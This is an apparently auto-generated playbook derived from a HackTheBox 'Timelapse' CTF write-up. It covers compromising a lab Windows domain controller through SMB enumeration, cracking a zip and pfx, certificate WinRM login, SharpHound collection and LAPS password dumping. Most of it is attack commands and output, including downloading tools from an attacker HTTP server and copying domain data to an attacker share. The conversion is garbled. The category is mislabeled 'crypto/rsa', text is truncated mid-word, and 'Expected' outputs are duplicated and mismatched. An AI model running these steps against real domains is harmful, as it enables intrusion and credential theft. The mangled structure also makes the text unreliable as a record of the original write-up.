# Timelapse

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8FCF84F952843FCA`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Timelapse/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Timelapse/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Timelapse machine, you'll learn: Enumerating SMB shares, cracking password protected zip file and pfx certificate, anti-virus bypass, privilege escalation via clear-text credentials in PowerShell history, dumping LAPS password, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Timelapse machine, you'll learn: Enumerating SMB shares, cracking password protected zip file and pfx certificate, anti-virus bypass, privilege escalation via clear-text credentials in PowerShell history, dumping LAPS password, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Timelapse and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- Service Enumeration (command 2)
- DNS on TCP port 53
- LDAP/S on TCP port 389, 636, 3268, 3269

## Tools

nmap, python, file, john, openssl, crackmapexec, impacket, bloodhound, evil-winrm, dig

## Phases

### enumeration: Service Enumeration

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 18 port are opened: Also, we can add new hosts from the nmap script scan (-sC) result to /etc/hosts: Moreover, the Kerberos service suggested that this machine is an Active Directory's Domain Controller.

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:28:37(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:28:39(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:28:55(HKT)]
└> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -Pn -oN scanning/rustscan.txt
[...]
Open {target_ip}:53
Open {target_ip}:88
Open {target_ip}:135
Open {target_ip}:139
Open {target_ip}:389
Open {target_ip}:445
Open {target_ip}:464
Open {target_ip}:593
Open {target_ip}:636
Open {target_ip}:3268
Open {target_ip}:3269
Open {target_ip}:5986
Open {target_ip}:9389
Open {target_ip}:49667
Open {target_ip}:49674
Open {target_ip}:49673
Open {target_ip}:49696
[...]
PORT      STATE SERVICE           REASON  VERSION
53/tcp    open  domain            syn-ack Simple DNS Plus
88/tcp    open  kerberos-sec      syn-ack Microsoft Windows Kerberos (server time: 2023-08-09 15:30:58Z)
135/tcp   open  msrpc             syn-ack Microsoft Windows RPC
139/tcp   open  netbios-ssn       syn-ack Microsoft Windows netbios-ssn
389/tcp   open  ldap              syn-ack Microsoft Wind
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:29:07(HKT)]
└> sudo nmap -v -sU -Pn $RHOSTS -oN scanning/nmap-udp-top1000.txt
[...]
PORT    STATE SERVICE
88/udp  open  kerberos-se

### enumeration: Service Enumeration (command 2)

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 18 port are opened: Also, we can add new hosts from the nmap script scan (-sC) result to /etc/hosts: Moreover, the Kerberos service suggested that this machine is an Active Directory's Domain Controller.

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:34:07(HKT)]
└> echo "$RHOSTS timelapse.htb dc01.timelapse.htb" | sudo tee -a /etc/hosts
{target_ip} timelapse.htb dc01.timelapse.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:28:55(HKT)]
└> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -Pn -oN scanning/rustscan.txt
[...]
Open {target_ip}:53
Open {target_ip}:88
Open {target_ip}:135
Open {target_ip}:139
Open {target_ip}:389
Open {target_ip}:445
Open {target_ip}:464
Open {target_ip}:593
Open {target_ip}:636
Open {target_ip}:3268
Open {target_ip}:3269
Open {target_ip}:5986
Open {target_ip}:9389
Open {target_ip}:49667
Open {target_ip}:49674
Open {target_ip}:49673
Open {target_ip}:49696
[...]
PORT      STATE SERVICE           REASON  VERSION
53/tcp    open  domain            syn-ack Simple DNS Plus
88/tcp    open  kerberos-sec      syn-ack Microsoft Windows Kerberos (server time: 2023-08-09 15:30:58Z)
135/tcp   open  msrpc             syn-ack Microsoft Windows RPC
139/tcp   open  netbios-ssn       syn-ack Microsoft Windows netbios-ssn
389/tcp   open  ldap              syn-ack Microsoft Wind
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:29:07(HKT)]
└> sudo nmap -v -sU -Pn $RHOSTS -oN scanning/nmap-udp-top1000.txt
[...]
PORT    STATE SERVICE
88/udp  open  kerberos-se

### analysis: DNS on TCP port 53

Enumerate DNS records: No records.

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:43:57(HKT)]
└> dig ANY timelapse.htb

; > DiG 9.18.16-1-Debian > ANY timelapse.htb
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NXDOMAIN, id: 33166
;; flags: qr rd ra ad; QUERY: 1, ANSWER: 0, AUTHORITY: 1, ADDITIONAL: 1

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 512
;; QUESTION SECTION:
;timelapse.htb.			IN	ANY

;; AUTHORITY SECTION:
.			86392	IN	SOA	a.root-servers.net. nstld.verisign-grs.com. 2023080900 1800 900 604800 86400

;; Query time: 3 msec
;; SERVER: {target_ip}#53({target_ip}) (TCP)
;; WHEN: Wed Aug 09 15:43:58 HKT 2023
;; MSG SIZE  rcvd: 117
```

### analysis: LDAP/S on TCP port 389, 636, 3268, 3269

Try to use ldapdomaindump as guest user to dump all the information about the domain: No result, which means we need valid domain user credentials.

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:45:21(HKT)]
└> mkdir ldapdomaindump
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:45:30(HKT)]
└> ldapdomaindump $RHOSTS -o ldapdomaindump/ 
[*] Connecting as anonymous user, dumping will probably fail. Consider specifying a username/password to login with
[*] Connecting to host...
[*] Binding to host
[+] Bind OK
[*] Starting domain dump
[+] Domain dump finished
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:46:03(HKT)]
└> ls -lah ldapdomaindump 
total 76K
drwxr-xr-x 2 siunam nam 4.0K Aug  9 15:45 .
drwxr-xr-x 5 siunam nam 4.0K Aug  9 15:45 ..
-rw-r--r-- 1 siunam nam  584 Aug  9 15:45 domain_computers_by_os.html
-rw-r--r-- 1 siunam nam  158 Aug  9 15:45 domain_computers.grep
-rw-r--r-- 1 siunam nam  917 Aug  9 15:45 domain_computers.html
-rw-r--r-- 1 siunam nam    2 Aug  9 15:45 domain_computers.json
-rw-r--r-- 1 siunam nam   72 Aug  9 15:45 domain_groups.grep
-rw-r--r-- 1 siunam nam  820

### analysis: SMB on TCP port 445

Enumerate SMB shares as guest user: Non-default share: Shares Listing directories on Shares: Hmm... What's that winrm_backup.zip in Dev directory? Let's download all of the files: In here, we downloaded a few files, those Word documents and the zip file looks interesting. Let's unzip winrm_backup.zip first: It requires password... We can crack it via zip2john and john: Cracked! Unzip it again with the cracked password: <REDACTED_SECRET> unzipped, it has a pfx file. A Personal Information Exchange (.pfx) Fil

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:31:17(HKT)]
└> smbmap -H $RHOSTS -u 'Guest' -p ''
[...]
[+] IP: {target_ip}:445	Name: {target_ip}                                      
        Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	IPC$                                              	READ ONLY	Remote IPC
	NETLOGON                                          	NO ACCESS	Logon server share 
	Shares                                            	READ ONLY	
	SYSVOL                                            	NO ACCESS	Logon server share
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|15:36:50(HKT)]
└> smbmap -H $RHOSTS -u 'Guest' -p '' -R 'Shares'
[+] IP: {target_ip}:445	Name: timelapse.htb                                     
        Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	Shares

### exploitation: Initial Foothold

Now, in the cracked legacyy_dev_auth.pfx's filename, it looks like the legacyy is a domain username, and dev suggests this domain user is in dev domain group? Also, the auth makes me thinking this certificate is used to do authentication. Hmm... Since WinRM is up, maybe domain user legacyy is using the certificate to WinRM into the Domain Controller? After fumbling around, I found this blog, which talks about WinRM certificate-based authentication: That being said, we can try to WinRM into domai

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse/smb_findings)-[2023.08.09|16:31:06(HKT)]
└> openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out legacyy_dev_auth.key
Enter Import Password:
<REDACTED_SECRET> PEM pass phrase:
Verifying - Enter PEM pass phrase:
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse/smb_findings)-[2023.08.09|16:31:59(HKT)]
└> openssl pkcs12 -in legacyy_dev_auth.pfx -clcerts -nokeys -out legacyy_dev_auth.crt
Enter Import Password:
<REDACTED_SECRET>
└> openssl rsa -in legacyy_dev_auth.key -out legacyy_dev_auth_decrypted.key
Enter pass phrase for legacyy_dev_auth.key:
writing RSA key
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse/smb_findings)-[2023.08.09|16:45:21(HKT)]
└> evil-winrm -S -i $RHOSTS -u legacyy -c legacyy_dev_auth.crt -k legacyy_dev_auth_decrypted.key 
[...]
*Evil-WinRM* PS C:\Users\legacyy\Documents> whoami; ipconfig /all
timelapse\legacyy

Windows IP Configuration

   Host Name . . . . . . . . . . . . : dc01
   Primary Dns Suffix  . . . . . . . : timelapse.htb
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No
   DNS Suffix Search List. . . . . . : timelapse.htb

Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . :
   Description . . . . . . . . . . . : vmxnet3 Ethernet Adapter
   Physical Address. . . . . . . . . : 00-50-56-B9-7B-4A
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   Link-local IPv6 Address . . . . . : fe80::4113:1f9:543d:6321%13(Preferred)
   IPv4 Address. . . . . . . . . . . : {target_ip}(Preferred)

...
*Evil-WinRM* PS C:\Users\legacyy\Desktop> type user.txt
{Redacted}

### analysis: legacyy to svc_deploy

After gaining initial foothold, we need to escalate our privilege. To do so, we need to enumerate the system. Domain users: Non-default domain user: babywyrm, legacyy, payl0ad, sinfulz, svc_deploy, thecybergeek, TRX We can also use Bloodhound and Sharphound to analyze the domain's attack paths. Transfer SharpHound collector: Note: You can also transfer files via evil-winrm's download and upload command. Upload the collected zip file via SMB: Unzip it: Use Bloodhound to view the collected data: I

Documented artifact:
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse/smb_findings)-[2023.08.09|17:02:44(HKT)]
└> python3 -m http.server -d /opt/SharpHound 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

**Expected:** *Evil-WinRM* PS C:\Users\legacyy\Desktop> net user /domain
[...]
-------------------------------------------------------------------------------
Administrator            babywyrm                 Guest
krbtgt                   legacyy                  payl0ad
sinfulz                  svc_deploy               thecybergeek
TRX
...
*Evil-WinRM* PS C:\Users\legacyy\Desktop> IWR -Uri http://{target_ip}/SharpHound.exe -OutFile SharpHound.exe
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ./SharpHound.exe --CollectionMethods All
2023-08-09T10:03:32.8558319-07:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
[...]
2023-08-09T10:04:17.7620823-07:00|INFORMATION|SharpHound Enumeration Completed at 10:04 AM on 8/9/2023! Happy Graphing!
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ls
[...]
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         8/9/2023  10:04 AM          12287 20230809100416_BloodHound.zip
-a----         8/9/2023  10:03 AM         908288 SharpHound.exe
-ar---         8/9/2023   8:29 AM             34 user

### analysis: legacyy to svc_deploy (command 2)

After gaining initial foothold, we need to escalate our privilege. To do so, we need to enumerate the system. Domain users: Non-default domain user: babywyrm, legacyy, payl0ad, sinfulz, svc_deploy, thecybergeek, TRX We can also use Bloodhound and Sharphound to analyze the domain's attack paths. Transfer SharpHound collector: Note: You can also transfer files via evil-winrm's download and upload command. Upload the collected zip file via SMB: Unzip it: Use Bloodhound to view the collected data: I

```bash
*Evil-WinRM* PS C:\Users\legacyy\Desktop> net use \\{target_ip}\attacker_share
The command completed successfully.
*Evil-WinRM* PS C:\Users\legacyy\Desktop> copy 20230809100416_BloodHound.zip \\{target_ip}\attacker_share\
```

**Expected:** *Evil-WinRM* PS C:\Users\legacyy\Desktop> net user /domain
[...]
-------------------------------------------------------------------------------
Administrator            babywyrm                 Guest
krbtgt                   legacyy                  payl0ad
sinfulz                  svc_deploy               thecybergeek
TRX
...
*Evil-WinRM* PS C:\Users\legacyy\Desktop> IWR -Uri http://{target_ip}/SharpHound.exe -OutFile SharpHound.exe
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ./SharpHound.exe --CollectionMethods All
2023-08-09T10:03:32.8558319-07:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
[...]
2023-08-09T10:04:17.7620823-07:00|INFORMATION|SharpHound Enumeration Completed at 10:04 AM on 8/9/2023! Happy Graphing!
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ls
[...]
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         8/9/2023  10:04 AM          12287 20230809100416_BloodHound.zip
-a----         8/9/2023  10:03 AM         908288 SharpHound.exe
-ar---         8/9/2023   8:29 AM             34 user

### analysis: legacyy to svc_deploy (command 3)

After gaining initial foothold, we need to escalate our privilege. To do so, we need to enumerate the system. Domain users: Non-default domain user: babywyrm, legacyy, payl0ad, sinfulz, svc_deploy, thecybergeek, TRX We can also use Bloodhound and Sharphound to analyze the domain's attack paths. Transfer SharpHound collector: Note: You can also transfer files via evil-winrm's download and upload command. Upload the collected zip file via SMB: Unzip it: Use Bloodhound to view the collected data: I

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|17:25:10(HKT)]
└> unzip 20230809100416_BloodHound.zip
Archive:  20230809100416_BloodHound.zip
  inflating: 20230809100416_computers.json
  inflating: 20230809100416_users.json
  inflating: 20230809100416_groups.json
  inflating: 20230809100416_containers.json
  inflating: 20230809100416_domains.json
  inflating: 20230809100416_gpos.json
  inflating: 20230809100416_ous.json
```

**Expected:** *Evil-WinRM* PS C:\Users\legacyy\Desktop> net user /domain
[...]
-------------------------------------------------------------------------------
Administrator            babywyrm                 Guest
krbtgt                   legacyy                  payl0ad
sinfulz                  svc_deploy               thecybergeek
TRX
...
*Evil-WinRM* PS C:\Users\legacyy\Desktop> IWR -Uri http://{target_ip}/SharpHound.exe -OutFile SharpHound.exe
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ./SharpHound.exe --CollectionMethods All
2023-08-09T10:03:32.8558319-07:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
[...]
2023-08-09T10:04:17.7620823-07:00|INFORMATION|SharpHound Enumeration Completed at 10:04 AM on 8/9/2023! Happy Graphing!
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ls
[...]
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         8/9/2023  10:04 AM          12287 20230809100416_BloodHound.zip
-a----         8/9/2023  10:03 AM         908288 SharpHound.exe
-ar---         8/9/2023   8:29 AM             34 user

### analysis: svc_deploy to Administrator

Since we're svc_deploy, and svc_deploy is a member of LAPS_Readers group, we can access the LAPS password! However, instead using LAPSToolkit.ps1, we can also use crackmapexec to dump LAPS passwords! Nice! We found a LAPS password! Now, we can WinRM into the Domain Controller's local Administrator, who is also a Domain Admins! Login as Administrator via evil-winrm: I'm Administrator (Domain Admins)! :D

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|18:13:17(HKT)]
└> crackmapexec ldap $RHOSTS -u svc_deploy -p '{Redacted}' --kdcHost $RHOSTS -M laps
SMB         {target_ip}    445    DC01             [*] Windows 10.0 Build 17763 x64 (name:DC01) (domain:timelapse.htb) (signing:True) (SMBv1:False)
LDAP        {target_ip}    389    DC01             [+] timelapse.htb\svc_deploy:{Redacted}
LAPS        {target_ip}    389    DC01             [*] Getting LAPS Passwords
LAPS        {target_ip}    389    DC01             Computer: DC01$                Password: <REDACTED_SECRET>
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Timelapse)-[2023.08.09|18:14:49(HKT)]
└> evil-winrm -S -i $RHOSTS -u Administrator -p '{Redacted}'
[...]
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami; ipconfig /all
timelapse\administrator

Windows IP Configuration

   Host Name . . . . . . . . . . . . : dc01
   Primary Dns Suffix  . . . . . . . : timelapse.htb
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No
   DNS Suffix Search List. . . . . . : timelapse.htb

Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . :
   Description . . . . . . . . . . . : vmxnet3 Ethernet Adapter
   Physical Address. . . . . . . . . : 00-50-56-B9-7B-4A
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   Link-local IPv6 Address . . . . . : fe80::4113:1f9:543d:6321%13(Preferred)
   IPv4 Address. . . . . . . . . . . : {target_ip}(Preferred)
   Subnet Mask . . . . . . . . . . . :

### analysis: Rooted

root.txt:

**Expected:** *Evil-WinRM* PS C:\Users\TRX\Desktop> type root.txt
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Timelapse/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Timelapse/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
